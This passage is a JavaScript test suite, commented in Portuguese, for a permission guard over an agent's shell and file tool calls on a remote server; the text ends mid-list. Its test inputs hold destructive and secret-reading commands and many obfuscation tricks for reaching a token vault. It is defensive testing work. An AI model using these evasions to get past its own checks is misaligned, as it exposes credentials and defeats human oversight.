/**
 * A suite do contrato de permissao (docs/G8-MIKOSHI-SERVIDOR.md secao 5).
 *
 * Por que ela existe em arquivo, e nao como script descartavel: a 8.3 foi
 * fechada com "38 casos de teste passando" que ninguem versionou, entao quem
 * mexeu no envelope depois nao tinha como saber o que ja tinha sido decidido
 * de proposito. Regra do projeto (secao 0.3.2): o que decide comportamento nao
 * pode viver em duas cabecas.
 *
 * O alvo do teste e o BUNDLE, e nao o .ts: e o bundle que vai para a VPS por
 * scp, entao e ele que decide de verdade. Rodar o build antes tambem prova que
 * ele compila.
 *
 *   npm run test:envelope
 */
import { execFileSync, execSync, spawn } from 'node:child_process'
import { copyFileSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { pathToFileURL } from 'node:url'
import { join, resolve } from 'node:path'

// ENVELOPE_BUNDLE aponta a suite para OUTRO bundle. Serve para uma coisa so, e
// que vale o parametro: rodar os casos contra o codigo de antes de uma mudanca
// e ver que falham exatamente os casos que a mudanca alega consertar — sem
// isso, "60/60 passaram" nao distingue teste que mede de teste que so concorda.
const bundle = process.env.ENVELOPE_BUNDLE
if (!bundle) {
  // Linha fixa, sem nada vindo de fora: o `execFileSync` seria o reflexo certo,
  // mas o Node 24 recusa `npm.cmd` sem shell (EINVAL), e passar shell junto com
  // lista de argumentos e que e a forma perigosa (DEP0190). String constante
  // resolve os dois.
  execSync('npm run --silent build:ponte:envelope', { stdio: 'inherit' })
}

const { decidir, registroDaRecusa } = await import(pathToFileURL(resolve(bundle ?? 'ponte/envelope.bundle.mjs')).href)

const RAIZ = '/home/jean'

/** Os motivos dos pisos novos (comparados sem acento). */
const COFRE = 'toca o cofre de acessos'
const CLIENTE = 'cliente de banco'

/** Atalho: quase todo caso e um comando de shell no chao remoto. */
const bash = (command) => ['Bash', { command }]

/**
 * Cada caso e [rotulo, entrada, esperado, ctxExtra?].
 *
 * `esperado` e 'liberar', 'copia' ou um trecho do motivo que a negacao deve
 * conter — checar o TEXTO do motivo importa: uma negacao certa pelo motivo
 * errado ensina a sessao a coisa errada (foi assim que `2>/dev/null` virou
 * "esta fora de /home/jean").
 */
const CASOS = [
  // ---------------------------------------------------------------- o chao
  ['chao: comando que o classificador nao conhece', bash('php -v'), 'liberar'],
  ['chao: git -C <pasta> log', bash('git -C /home/jean/projetos/dkt log --oneline -5'), 'liberar'],
  [
    'chao: leitura de arquivo dentro do chao',
    bash('cat /home/jean/atividades/x/SPEC.md'),
    'liberar'
  ],
  ['chao: caminho relativo', bash('cat src/main/risco.ts'), 'liberar'],
  ['chao: URL http nao e caminho', bash('curl -s https://exemplo.com/api/v1'), 'liberar'],
  [
    'chao: Write dentro do chao guarda copia',
    ['Write', { file_path: '/home/jean/a.txt', content: 'x' }],
    'copia'
  ],
  ['chao: rm de arquivo nomeado guarda copia', bash('rm lixo.txt'), 'copia'],
  // Este caso media um BURACO ate 2026-09-05, e agora mede o conserto: o
  // extrairCaminhos descartava todo token comecado por "/" (heranca das chaves
  // do Windows, tipo `/s`), entao caminho absoluto do Linux nunca virava alvo
  // de copia e a remocao passava sem lixeira. Era buraco na PROMESSA de
  // guardar o original, nao na permissao — e o pior jeito de errar, porque so
  // aparece quando alguem precisa do arquivo de volta.
  ['rm com caminho absoluto agora vai para a lixeira', bash('rm /home/jean/lixo.txt'), 'copia'],
  ['chao: til expande para a home remota', bash('ls ~/projetos'), 'liberar'],

  ['fora do chao: cat /etc/hosts', bash('cat /etc/hosts'), 'esta fora de /home/jean'],
  [
    'fora do chao: escrever em /tmp',
    ['Write', { file_path: '/tmp/x', content: 'y' }],
    'esta fora de /home/jean'
  ],
  ['fora do chao: subir com ../', bash('cat ../../etc/hosts'), 'sobe para fora'],
  // Este tambem media um buraco e agora mede o conserto (secao 6.16): a regra
  // de usuarios casava `passwd` DENTRO de `/etc/passwd`, entao a negacao saia
  // certa pelo motivo errado. Com as regras de comando ancoradas no nome, quem
  // responde e a regra de caminho — que e a verdade sobre o que ha de errado
  // com `cat ../../etc/passwd`.
  [
    'tokenizacao: /etc/passwd estaciona pela regra de CAMINHO',
    bash('cat ../../etc/passwd'),
    'sobe para fora'
  ],

  // ------------------------------------------------------------ o piso, §5.3
  //
  // git push: G8.8.8b. Deixou de ser piso incondicional — a branch da
  // atividade agora e' publicada ao concluir. O que continua no piso e'
  // exatamente a lista de docs/G8-MIKOSHI-SERVIDOR.md §5.3, uma regra por
  // caso, mais o caso que libera para provar que a excecao existe de verdade.
  ['piso: push para develop por nome', bash('git push origin develop'), 'publica em "develop"'],
  ['piso: push para master por nome', bash('git push origin master'), 'publica em "master"'],
  [
    'piso: push para a branchBase do ambiente, por nome',
    bash('git push origin release/2026'),
    'publica em "release/2026"',
    { branchBase: 'release/2026' }
  ],
  [
    'piso: push para develop por REFSPEC (origem diferente do destino)',
    bash('git push origin fix/x:develop'),
    'publica em "develop"'
  ],
  ['piso: --force', bash('git push --force origin fix/x'), 'reescreve historia'],
  ['piso: -f curto', bash('git push -f origin fix/x'), 'reescreve historia'],
  [
    'piso: --force-with-lease',
    bash('git push --force-with-lease origin fix/x'),
    'reescreve historia'
  ],
  ['piso: --all', bash('git push --all origin'), 'publica mais do que a branch'],
  ['piso: --mirror', bash('git push --mirror origin'), 'publica mais do que a branch'],
  ['piso: --tags', bash('git push --tags origin'), 'publica mais do que a branch'],
  ['piso: push sem remoto nem branch', bash('git push'), 'sem branch explicita'],
  [
    'piso: push com remoto mas sem refspec (upstream implicito)',
    bash('git push origin'),
    'sem branch explicita'
  ],
  [
    'piso: push de HEAD estando em develop',
    bash('git push origin HEAD'),
    'publica em "develop"',
    { branchAtual: 'develop' }
  ],
  [
    'piso: push de HEAD estando em master',
    bash('git push origin HEAD'),
    'publica em "master"',
    { branchAtual: 'master' }
  ],
  [
    'piso: refspec de delecao apaga branch no remoto',
    bash('git push origin :fix/x'),
    'refspec de delecao'
  ],
  [
    'piso: git -C <pasta> push tambem cai na regra',
    bash('git -C /home/jean/projetos/dkt push origin develop'),
    'publica em "develop"'
  ],
  [
    'piso: merge estando em develop',
    bash('git merge origin/develop'),
    'branch entrando nela',
    { branchAtual: 'develop' }
  ],
  [
    'piso: merge estando em master',
    bash('git merge origin/master'),
    'branch entrando nela',
    { branchAtual: 'master' }
  ],

  // O que LIBERA, para provar que a excecao existe de verdade e nao e' so
  // "tudo continua bloqueado com texto novo".
  [
    'libera: push da branch da atividade, por nome explicito',
    bash('git push origin feat/minha-atividade'),
    'liberar'
  ],
  [
    'libera: push de HEAD estando na branch da atividade (nao numa base)',
    bash('git push origin HEAD'),
    'liberar',
    { branchAtual: 'feat/minha-atividade' }
  ],
  [
    'libera: -u na publicacao inicial da branch da atividade',
    bash('git push -u origin feat/minha-atividade'),
    'liberar'
  ],
  [
    'libera: merge trazendo develop PARA DENTRO da branch da atividade',
    bash('git merge develop'),
    'liberar',
    { branchAtual: 'feat/minha-atividade' }
  ],
  ['piso: git svn dcommit continua sem excecao', bash('git svn dcommit'), 'so o Jean empurra'],
  ['piso: npm publish', bash('npm publish'), 'publica pacote'],
  ['piso: gh pr create', bash('gh pr create --fill'), 'publica pacote'],
  ['piso: sudo', bash('sudo systemctl restart nginx'), 'mexe no sistema'],
  ['piso: apt install', bash('apt install jq'), 'mexe no sistema'],
  ['piso: npm install global', bash('npm install -g typescript'), 'pacote GLOBAL'],
  ['piso: curl -X POST', bash('curl -X POST https://exemplo.com/x'), 'envia dados para fora'],
  ['piso: curl --data', bash('curl --data @a.json https://exemplo.com/x'), 'envia dados para fora'],
  ['piso: scp para outra maquina', bash('scp a.txt outro:/tmp/'), 'age em outra maquina'],
  ['piso: ler .env', bash('cat /home/jean/projetos/dkt/.env'), 'toca segredo'],
  ['piso: ler chave ssh', bash('cat /home/jean/.ssh/id_ed25519'), 'toca segredo'],
  ['piso: git reset --hard', bash('git reset --hard HEAD~1'), 'apaga sem copia'],
  ['piso: git clean -fdx', bash('git clean -fdx'), 'apaga sem copia'],
  // 17/11 (fase 1 da REIN): o dev conferiu um vermelho antigo guardando e restaurando a árvore. Só o stash que MEXE na árvore cai; list/show leem.
  ['piso: git stash push -u (o caso real)', bash('git stash push -u -m "fase1-teste-base" >/dev/null && php artisan test; git stash pop'), 'git stash'],
  ['piso: git stash pop', bash('git stash pop'), 'git stash'],
  ['piso: git stash sozinho', bash('git stash'), 'git stash'],
  ['piso: git -C <pasta> stash', bash('git -C /home/jean/projetos/dkt stash push'), 'git stash'],
  ['git stash list passa', bash('git stash list'), 'liberar'],
  ['git stash show passa', bash('git stash show -p stash@{0}'), 'liberar'],
  ['git show <base>:<arquivo> passa (o jeito certo)', bash('git show origin/main:tests/Feature/RotasFechadasTest.php'), 'liberar'],
  ['git commit com "git stash" na mensagem passa', bash('git commit -m "troca o git stash por git show"'), 'liberar'],
  ['git worktree add passa (o outro jeito certo)', bash('git worktree add /home/jean/atividades/x/base origin/main'), 'liberar'],
  ['piso: mcp desconhecida', ['mcp__outro__coisa', { x: 1 }], 'nao faz parte do envelope'],
  ['chao: mcp da Mikoshi que so observa', ['mcp__mikoshi__listar_projetos', {}], 'liberar'],

  // ---------------------------------- revisor (8.7a): dentro do chao, so le
  ['revisor: git diff passa', bash('git diff'), 'liberar', { somenteLeitura: true }],
  [
    'revisor: Write estaciona',
    ['Write', { file_path: '/home/jean/a.txt', content: 'x' }],
    'sessao e de REVISAO',
    { somenteLeitura: true }
  ],
  [
    'revisor: motivo do piso ganha do motivo da revisao',
    bash('git push'),
    'sem branch explicita',
    { somenteLeitura: true }
  ],
  // G23 §2 (2026-09-13, decisao do Jean): o revisor pode rodar o comando de
  // TESTE do projeto, mesmo nao sendo "livre" no risco.ts.
  ['revisor: npm test libera', bash('npm test'), 'liberar', { somenteLeitura: true }],
  [
    'revisor: npm test com cauda continua estacionando',
    bash('npm test && rm x'),
    'sessao e de REVISAO',
    { somenteLeitura: true }
  ],
  [
    'revisor: comando de teste extra do ambiente libera',
    bash('node scripts/rodar-suite.mjs'),
    'liberar',
    { somenteLeitura: true, comandosDeTeste: ['node scripts/rodar-suite.mjs'] }
  ],

  // ------------------------------------------------- NOVO: pseudo-dispositivos
  ['dev: 2>/dev/null nao sai do chao', bash('cat vigia.log 2>/dev/null'), 'liberar'],
  ['dev: >/dev/null nao vira alvo de copia', bash('ls -la /home/jean > /dev/null'), 'liberar'],
  ['dev: /dev/null 2>&1 na forma completa', bash('node x.mjs > /dev/null 2>&1'), 'liberar'],
  ['dev: /dev/null entre aspas', bash('cat a.txt 2>"/dev/null"'), 'liberar'],
  [
    'dev: /dev/stdout, /dev/stderr, /dev/stdin',
    bash('echo oi > /dev/stdout; cat /dev/stdin; echo x > /dev/stderr'),
    'liberar'
  ],
  [
    'dev: /dev/urandom e /dev/zero',
    bash('head -c 16 /dev/urandom | xxd; dd if=/dev/zero of=lixo bs=1 count=1'),
    'liberar'
  ],
  [
    'dev: revisor tambem pode descartar saida',
    bash('cat vigia.log 2>/dev/null'),
    'liberar',
    { somenteLeitura: true }
  ],
  [
    'dev: rm com 2>/dev/null ainda copia o alvo de verdade',
    bash('rm lixo.txt 2>/dev/null'),
    'copia'
  ],
  // O outro lado: disco de verdade NAO virou chao.
  ['dev: /dev/sda continua fora do chao', bash('cat /dev/sda1'), 'esta fora de /home/jean'],
  [
    'dev: escrever em /dev/sda continua fora do chao',
    bash('dd if=lixo of=/dev/sda'),
    'esta fora de /home/jean'
  ],
  ['dev: /dev/mapper nao esta na lista', bash('ls /dev/mapper'), 'esta fora de /home/jean'],
  ['dev: /dev/NULL maiusculo nao e o idioma', bash('cat a 2>/dev/NULL'), 'esta fora de /home/jean'],

  // ------------------------------------------------------------- NOVO: crontab
  ['cron: crontab -l lista', bash('crontab -l'), 'liberar'],
  [
    'cron: crontab -l no fim de um encadeamento',
    bash('cat vigia.log; date; crontab -l'),
    'liberar'
  ],
  ['cron: crontab -l | grep', bash('crontab -l | grep vigia'), 'liberar'],
  ['cron: crontab -l > arquivo no chao', bash('crontab -l > /home/jean/cron.txt'), 'copia'],
  ['cron: crontab -u jean -l', bash('crontab -u jean -l'), 'liberar'],
  ['cron: crontab -l -u jean', bash('crontab -l -u jean'), 'liberar'],
  ['cron: revisor tambem pode listar', bash('crontab -l'), 'liberar', { somenteLeitura: true }],
  [
    'cron: crontab -l com outro campo de entrada',
    ['Bash', { command: 'crontab -l', cwd: '/home/jean/projetos/dkt' }],
    'liberar'
  ],
  // O outro lado: tudo que ESCREVE segue no piso.
  ['cron: crontab -e escreve', bash('crontab -e'), 'agendamento no cron'],
  ['cron: crontab -r apaga', bash('crontab -r'), 'agendamento no cron'],
  ['cron: crontab <arquivo> instala', bash('crontab meu.cron'), 'agendamento no cron'],
  ['cron: crontab - le da entrada padrao', bash('crontab -'), 'agendamento no cron'],
  ['cron: crontab -u jean arquivo', bash('crontab -u jean novo.cron'), 'agendamento no cron'],
  [
    'cron: listar e depois escrever nao passa pelo -l da frente',
    bash('crontab -l; crontab -e'),
    'agendamento no cron'
  ],
  ['cron: flag colada nao e -l', bash('crontab -lr'), 'agendamento no cron'],
  ['cron: sudo crontab -l ainda e sudo', bash('sudo crontab -l'), 'mexe no sistema'],

  // ------------------------------------------- NOVO: tokenizacao (secao 6.16)
  //
  // Primeiro os falsos positivos que a mudanca alega tirar: palavra que so era
  // perigosa por APARECER, em posicao onde ela e argumento e nao comando.
  ['token: grep ssh nao age em outra maquina', bash('grep ssh vigia.log'), 'liberar'],
  ['token: ler um arquivo com rsync no nome', bash('cat notas-sobre-rsync.md'), 'liberar'],
  ['token: ler um arquivo com mail no nome', bash('cat lista-de-mail.txt'), 'liberar'],
  ['token: ler um log com mount no nome', bash('grep -n falha mount.log'), 'liberar'],
  ['token: git check-ignore e leitura pura', bash('git check-ignore -v build/app.js'), 'liberar'],
  [
    'token: revisor tambem pode git check-ignore',
    bash('git check-ignore -v build/app.js'),
    'liberar',
    { somenteLeitura: true }
  ],
  [
    'token: check-ignore com -C ainda e leitura',
    bash('git -C /home/jean/projetos/dkt check-ignore .IA/plano.md'),
    'liberar',
    { somenteLeitura: true }
  ],
  ['token: crontab -l descartando erro', bash('crontab -l 2>/dev/null'), 'liberar'],

  // E agora o outro lado — a parte que importa: tokenizar NAO afrouxou.
  ['token: todo segmento e avaliado, nao so o primeiro', bash('ls | rm -rf /'), 'esta fora de'],
  ['token: segundo segmento com ssh', bash('cat notas.md; ssh outro ls'), 'age em outra maquina'],
  [
    'token: escrever fora do chao continua estacionando',
    bash('echo x > /etc/passwd'),
    'esta fora de'
  ],
  ['token: escrever DENTRO do chao guarda copia', bash('echo x > /home/jean/a.txt'), 'copia'],
  ['token: passwd como comando ainda e sistema', bash('passwd jean'), 'mexe no sistema'],
  ['token: chown como comando ainda e sistema', bash('chown jean /home/jean/a'), 'mexe no sistema'],
  ['token: mount como comando ainda e sistema', bash('mount /dev/sdb1 /mnt'), 'mexe no sistema'],
  // Desembrulho: ancorar no nome do comando sem olhar dentro de `bash -c`,
  // `$(...)` e `-exec` teria trocado falso positivo por falso NEGATIVO, que e o
  // lado caro de errar (e o furo que a pesquisa do GitPwned descreve).
  ['token: bash -c esconde o ssh', bash('bash -c "ssh outro ls"'), 'age em outra maquina'],
  ['token: bash -c esconde o rm -rf /', bash("bash -c 'rm -rf /'"), 'esta fora de'],
  [
    'token: substituicao de comando com ssh',
    bash('echo $(ssh outro hostname)'),
    'age em outra maquina'
  ],
  ['token: substituicao com crase saindo do chao', bash('cat `ls /etc`'), 'esta fora de'],
  [
    'token: find -exec saindo do chao',
    bash('find . -name x -exec cat /etc/shadow \\;'),
    'esta fora de'
  ],
  ['token: nohup nao esconde o ssh', bash('nohup ssh outro ls &'), 'age em outra maquina'],
  ['token: xargs nao esconde o umount', bash('cat lista | xargs umount'), 'mexe no sistema'],
  // O caminho colado num argumento com `=` continua sendo caminho — trocar
  // substring por token abriria exatamente este buraco se ninguem olhasse.
  [
    'token: caminho depois de = continua visivel',
    bash('node app.js --config=/etc/x'),
    'esta fora de'
  ],
  ['token: atribuicao de variavel nao esconde caminho', bash('PATH=/etc/evil ls'), 'esta fora de'],
  // REIN 0.1b (2026-10-21): VITE_* é texto do bundle, não lugar no disco
  ['vite: VITE_BASE com caminho de URL libera o build', bash('VITE_BASE=/ctrle7/6.6.0/ VITE_API_URL=/ctrle7/bridge/6.6.0/api/v1 npm run build'), 'liberar'],
  ['vite: so o prefixo VITE_ escapa do chao — OUTDIR=/etc continua fora', bash('OUTDIR=/etc/x npm run build'), 'esta fora de'],
  // BT (AVALIACAO-FECHAMENTO-REIN, 30/10): dentro de um script inteiro (bash -lc '…') o corte por "=" virava "/ctrle7/6.6.0/ VITE_API_URL"
  ['vite (BT): VITE_ dentro de bash -lc tambem libera o build', bash("bash -lc 'source ~/.nvm/nvm.sh; nvm use; VITE_BASE=/ctrle7/6.6.0/ VITE_API_URL=/ctrle7/bridge/6.6.0/api/v1 npm run build' 2>&1 | tail -60"), 'liberar'],
  ['vite (BT): dentro de bash -lc, OUTDIR=/etc continua fora', bash("bash -lc 'OUTDIR=/etc/x npm run build'"), 'esta fora de'],
  ['token: dd of= fora do chao', bash('dd if=/dev/zero of=/etc/x'), 'esta fora de'],
  ['token: caminho entre aspas continua caminho', bash('cat "/etc/hosts"'), 'esta fora de'],
  ['token: pipe com segundo comando lendo fora', bash('cat a.txt | tee /etc/x'), 'esta fora de'],

  // -------------------------------------------------- NOVO: G.8.8a, ambientes
  //
  // O ".env.ambientes" e' o arquivo de segredo do plano G8.8-AMBIENTE-DKT: o
  // regex de segredo (que casa ".env" em qualquer posicao, palavra inteira)
  // ja cobre esse nome sem mudanca nenhuma — o caso serve para PROVAR isso,
  // nao para introduzir regra nova.
  [
    'g8.8: .env.ambientes e segredo',
    bash('cat /home/jean/projetos/dkt/.env.ambientes'),
    'toca segredo'
  ],

  // A regra nova de verdade: destino de conexao fora da maquina (razao 1 do
  // G8.8-AMBIENTE-DKT contra a VPN — raio de dano). Um cliente de banco
  // apontando para IP/host que nao e' esta maquina estaciona; localhost e o
  // nome do conteiner descartavel (`mssql`) continuam liberados.
  [
    'g8.8: sqlcmd -S <ip> estaciona',
    bash('sqlcmd -S 10.0.0.5 -Q "SELECT 1"'),
    'conecta num banco fora desta maquina'
  ],
  ['g8.8: sqlcmd -S localhost libera', bash('sqlcmd -S localhost -Q "SELECT 1"'), 'liberar'],
  ['g8.8: sqlcmd -S mssql (conteiner) libera', bash('sqlcmd -S mssql -Q "SELECT 1"'), 'liberar'],
  [
    'g8.8: mysql -h <host> estaciona',
    bash('mysql -h db.dkt.com.br -e "select 1"'),
    'conecta num banco fora desta maquina'
  ],
  ['g8.8: psql --host=127.0.0.1 libera', bash('psql --host=127.0.0.1 -c "select 1"'), 'liberar'],

  // php artisan migrate:fresh e tinker: liberam porque sao CHAO, nao porque
  // sao seguros em si — o banco da VPS e' um conteiner descartavel (decisao
  // registrada em G8.8-AMBIENTE-DKT), e o chao ja libera qualquer comando que
  // o risco.ts nao saiba classificar como reversivel identificavel. Nao e'
  // regra nova: e' o comportamento de sempre, agora com nome no teste.
  [
    'g8.8: php artisan migrate:fresh libera (chao, banco descartavel)',
    bash('php artisan migrate:fresh'),
    'liberar'
  ],
  ['g8.8: php artisan tinker libera (chao)', bash('php artisan tinker'), 'liberar'],

  // O outro lado continua igual: comando remoto de verdade estaciona.
  [
    'g8.8: ssh dkt-homologacao continua estacionando',
    bash('ssh dkt-homologacao tail -n 50 x.log'),
    'age em outra maquina'
  ],

  // raizesExtras: leitura fora do chao, quando declarada explicitamente.
  [
    'g8.8: raizesExtras libera leitura dentro dela',
    bash('tail /var/log/nginx/error.log'),
    'liberar',
    { raiz: '/var/www/br', raizesExtras: ['/var/log/nginx'] }
  ],
  [
    'g8.8: raizesExtras nao libera o que esta fora dela',
    bash('cat /etc/shadow'),
    'esta fora de',
    { raiz: '/var/www/br', raizesExtras: ['/var/log/nginx'] }
  ],

  // -------------------------------------------- NOVO: G.22, cofre de acessos
  //
  // ~/acessos guarda os tokens de conta (GitHub, Vercel, Railway) que os
  // servidores MCP recebem pelo ambiente do processo. O piso nega qualquer
  // forma de tocar a pasta, mesmo dentro do chao (RAIZ aqui e /home/jean, que
  // e' o proprio home remoto).
  ['cofre: cat com til', bash('cat ~/acessos/github-token'), 'toca o cofre de acessos'],
  ['cofre: ls com $HOME', bash('ls $HOME/acessos'), 'toca o cofre de acessos'],
  [
    'cofre: caminho absoluto /home/<qualquer>/acessos',
    bash('cat /home/outrouser/acessos/vercel-token'),
    'toca o cofre de acessos'
  ],
  ['cofre: grep -r na pasta', bash('grep -r token ~/acessos'), 'toca o cofre de acessos'],
  ['cofre: find na pasta', bash('find ~/acessos -type f'), 'toca o cofre de acessos'],
  ['cofre: tar da pasta inteira', bash('tar czf x.tar.gz ~/acessos'), 'toca o cofre de acessos'],
  ['cofre: cp para fora', bash('cp -r ~/acessos /tmp/x'), 'toca o cofre de acessos'],
  [
    'cofre: source de um arquivo dentro',
    bash('source ~/acessos/env.sh'),
    'toca o cofre de acessos'
  ],
  [
    'cofre: Read da ferramenta embutida',
    ['Read', { file_path: '/home/jean/acessos/github-token' }],
    'toca o cofre de acessos'
  ],
  [
    'cofre: Grep da ferramenta embutida (campo path)',
    ['Grep', { pattern: 'token', path: '/home/jean/acessos' }],
    'toca o cofre de acessos'
  ],
  // O outro lado: um arquivo do PROPRIO projeto chamado "acessos" nao e o
  // cofre — so a pasta da HOME e.
  ['cofre: arquivo do projeto chamado acessos.md libera', bash('cat docs/acessos.md'), 'liberar'],
  ['cofre: grep pela palavra solta "acessos" libera', bash('grep -r acessos src/'), 'liberar'],
  [
    'cofre: Read de um arquivo do projeto chamado acessos.md libera',
    ['Read', { file_path: '/home/jean/docs/acessos.md' }],
    'liberar'
  ],

  // ---- Dez/2026: o piso do cofre olha o caminho RESOLVIDO, nao so o texto (src/main/cofre.ts). Cada linha do relato da revisao de ataque
  // tem o seu caso; depois vem a familia de variacoes e, no fim, o que NAO pode quebrar.
  ['cofre resolvido: Read com /./', ['Read', { file_path: '/home/jean/./acessos/rein/segredos.env' }], COFRE],
  ['cofre resolvido: Read com //', ['Read', { file_path: '/home/jean//acessos/rein/segredos.env' }], COFRE],
  ['cofre resolvido: Read com ..', ['Read', { file_path: '/home/jean/projetos/../acessos/rein/segredos.env' }], COFRE],
  ['cofre resolvido: Read com $HOME e /./', ['Read', { file_path: '$HOME/./acessos/x' }], COFRE],
  ['cofre resolvido: Read relativo com a sessao no home', ['Read', { file_path: 'acessos/rein/x' }], COFRE, { pastaDaSessao: '/home/jean' }],
  ['cofre resolvido: Read relativo com .. a partir do projeto', ['Read', { file_path: '../../acessos/rein/x' }], COFRE, { pastaDaSessao: '/home/jean/projetos/p' }],
  ['cofre resolvido: Write com glob', ['Write', { file_path: '/home/jean/acesso*/x', content: '' }], COFRE],
  ['cofre resolvido: NotebookEdit com //', ['NotebookEdit', { notebook_path: '/home/jean//acessos/n.ipynb', new_source: 'x' }], COFRE],
  ['cofre resolvido: Glob com o cofre no padrao', ['Glob', { pattern: '/home/jean/acessos/**' }], COFRE],
  ['cofre resolvido: Glob a partir da casa varre o cofre', ['Glob', { pattern: '**/*.env', path: '/home/jean' }], COFRE],
  ['cofre resolvido: Glob com padrao que casa acessos', ['Glob', { pattern: 'acess*/**', path: '/home/jean' }], COFRE],
  ['cofre resolvido: Grep com a casa como pasta de busca', ['Grep', { pattern: 'TOKEN', path: '/home/jean' }], COFRE],
  ['cofre resolvido: Grep com ~ como pasta de busca', ['Grep', { pattern: 'TOKEN', path: '~' }], COFRE],
  ['cofre resolvido: Grep sem pasta, com a sessao no home', ['Grep', { pattern: 'TOKEN' }], COFRE, { pastaDaSessao: '/home/jean' }],
  ['cofre resolvido: Grep com glob que sobe ate o cofre', ['Grep', { pattern: 'T', path: '/home/jean/projetos/x', glob: '../../acessos/**' }], COFRE],
  ['cofre resolvido: Bash cat com acesso*', bash('cat ~/acesso*/rein/segredos.env'), COFRE],
  ['cofre resolvido: Bash cat com acess?s', bash('cat ~/acess?s/x'), COFRE],
  ['cofre resolvido: Bash cat com ac[e]ssos', bash('cat ~/ac[e]ssos/x'), COFRE],
  ['cofre resolvido: Bash cat com *cessos', bash('cat ~/*cessos/x'), COFRE],
  ['cofre resolvido: Bash cat com * no lugar da pasta', bash('cat ~/*/rein/x'), COFRE],
  ['cofre resolvido: Bash cat com chaves', bash('cat ~/{acessos,x}/rein/x'), COFRE],
  ['cofre resolvido: Bash cd ~ && cd acessos/rein && cat', bash('cd ~ && cd acessos/rein && cat segredos.env'), COFRE],
  ['cofre resolvido: Bash cd /home/jean && > acessos/...', bash('cd /home/jean && echo x > acessos/rein/escrita-de-massa.json'), COFRE],
  ['cofre resolvido: Bash cd ~; cat acessos/x', bash('cd ~; cat acessos/rein/x'), COFRE],
  ['cofre resolvido: Bash cd em linha separada', bash('cd ~\ncat acessos/rein/x'), COFRE],
  ['cofre resolvido: Bash pushd', bash('pushd ~ && cat acessos/x'), COFRE],
  ['cofre resolvido: Bash cd acessos e depois relativo', bash('cd /home/jean && cd acessos && cat rein/x'), COFRE],
  ['cofre resolvido: Bash pasta desconhecida (cd $X) e acessos/ relativo', bash('cd $X && cat acessos/rein/x'), COFRE],
  ['cofre resolvido: Bash pasta desconhecida (cd $(...)) e acessos/ relativo', bash('cd "$(dirname $0)" && cat acessos/rein/x'), COFRE],
  ['cofre resolvido: Bash pasta desconhecida e cd acessos', bash('cd $X && cd acessos && cat rein/x'), COFRE],
  ["cofre resolvido: Bash aspas vazias ac''essos", bash("echo x > ~/ac''essos/rein/x.json"), COFRE],
  ['cofre resolvido: Bash aspas em volta de pedaco', bash('echo x > ~/"ac"essos/x'), COFRE],
  ['cofre resolvido: Bash barra invertida', bash('cat ~/ac\\essos/x'), COFRE],
  ['cofre resolvido: Bash glob acesso?', bash('echo x > ~/acesso?/rein/x.json'), COFRE],
  ['cofre resolvido: Bash ~/./', bash('echo x > ~/./acessos/rein/x.json'), COFRE],
  ['cofre resolvido: Bash ${HOME}', bash('echo x > ${HOME}/acessos/rein/x.json'), COFRE],
  ['cofre resolvido: Bash $HOME//', bash('echo x > $HOME//acessos/rein/x.json'), COFRE],
  ['cofre resolvido: Bash com .. no meio', bash('cat /home/jean/projetos/../acessos/x'), COFRE],
  ['cofre resolvido: Bash variavel nao resolvida antes de acessos', bash('cat $X/acessos/x'), COFRE],
  ["cofre resolvido: link ln -s ac''essos", bash("ln -s ~/ac''essos/rein/massa-criada.jsonl /home/jean/projetos/p/l"), COFRE],
  ['cofre resolvido: link ln -s com alvo relativo contado a partir do link', bash('cd /home/jean/projetos/p && ln -s ../../acessos/rein lnk'), COFRE],
  ['cofre resolvido: link cp -s com glob', bash('cp -s ~/acesso*/x /home/jean/projetos/p/'), COFRE],
  ['cofre resolvido: grep -r na casa leva o cofre junto', bash('grep -r TOKEN ~'), COFRE],
  ['cofre resolvido: grep -rn em /home/jean', bash('grep -rn TOKEN /home/jean'), COFRE],
  ['cofre resolvido: rg na casa', bash('rg TOKEN ~'), COFRE],
  ['cofre resolvido: rg sem pasta com o cd na casa', bash('cd ~ && rg TOKEN'), COFRE],
  ['cofre resolvido: grep -r . com o cd na casa', bash('cd ~ && grep -r TOKEN .'), COFRE],
  ['cofre resolvido: find na casa com -exec', bash('find ~ -name "*.env" -exec cat {} +'), COFRE],
  ['cofre resolvido: tar da casa', bash('tar czf /home/jean/x.tgz ~'), COFRE],
  ['cofre resolvido: cp -r da casa', bash('cp -r ~ /home/jean/copia'), COFRE],
  ['cofre resolvido: ls ~/* lista o cofre', bash('ls ~/*'), COFRE],
  ["cofre resolvido: node -e monta o caminho com homedir e 'ac'+'essos'", bash(`node -e "require('fs').readFileSync(require('os').homedir()+'/ac'+'essos/rein/x')"`), COFRE],
  ["cofre resolvido: python -c com expanduser e 'acess'+'os'", bash(`python3 -c "import os;print(open(os.path.expanduser('~')+'/acess'+'os/x').read())"`), COFRE],
  ['cofre resolvido: perl -e com $ENV{HOME} e pedacos', bash(`perl -e 'open F, $ENV{HOME}."/acess"."os/x"; print <F>'`), COFRE],
  ['cofre resolvido: php -r com getenv e pedacos', bash(`php -r 'echo file_get_contents(getenv("HOME")."/ac"."essos/x");'`), COFRE],
  ["cofre resolvido: node -e com as letras em lista", bash(`node -e "const d=['a','c','e','s','s','o','s'].join(''); require('fs').readdirSync(process.env.HOME+'/'+d)"`), COFRE],
  // O que NAO pode quebrar: o projeto tem as suas proprias pastas e arquivos chamados acessos.
  ['cofre resolvido (livre): src/acessos/ listado', bash('ls src/acessos/'), 'liberar'],
  ['cofre resolvido (livre): arquivo dentro de src/acessos/', bash('cat src/acessos/index.ts'), 'liberar'],
  ['cofre resolvido (livre): cd src/acessos', bash('cd src/acessos && ls'), 'liberar'],
  ['cofre resolvido (livre): docs/acessos.md', bash('cat ./docs/acessos.md'), 'liberar'],
  ['cofre resolvido (livre): git log de docs/acessos.md', bash('git log -- docs/acessos.md'), 'liberar'],
  ['cofre resolvido (livre): grep -rn de "acessos/rein" no codigo', bash('grep -rn "acessos/rein" src/ docs/'), 'liberar'],
  ['cofre resolvido (livre): pasta desconhecida e grep da palavra', bash('cd $X && grep -r acessos src/'), 'liberar'],
  ['cofre resolvido (livre): pasta desconhecida e docs/acessos.md', bash('cd $X && cat docs/acessos.md'), 'liberar'],
  ['cofre resolvido (livre): acessos dentro de um projeto', bash('cat /home/jean/projetos/x/acessos/a.txt'), 'liberar'],
  ['cofre resolvido (livre): cd no projeto e ls acessos', bash('cd ~/projetos/x && ls acessos'), 'liberar'],
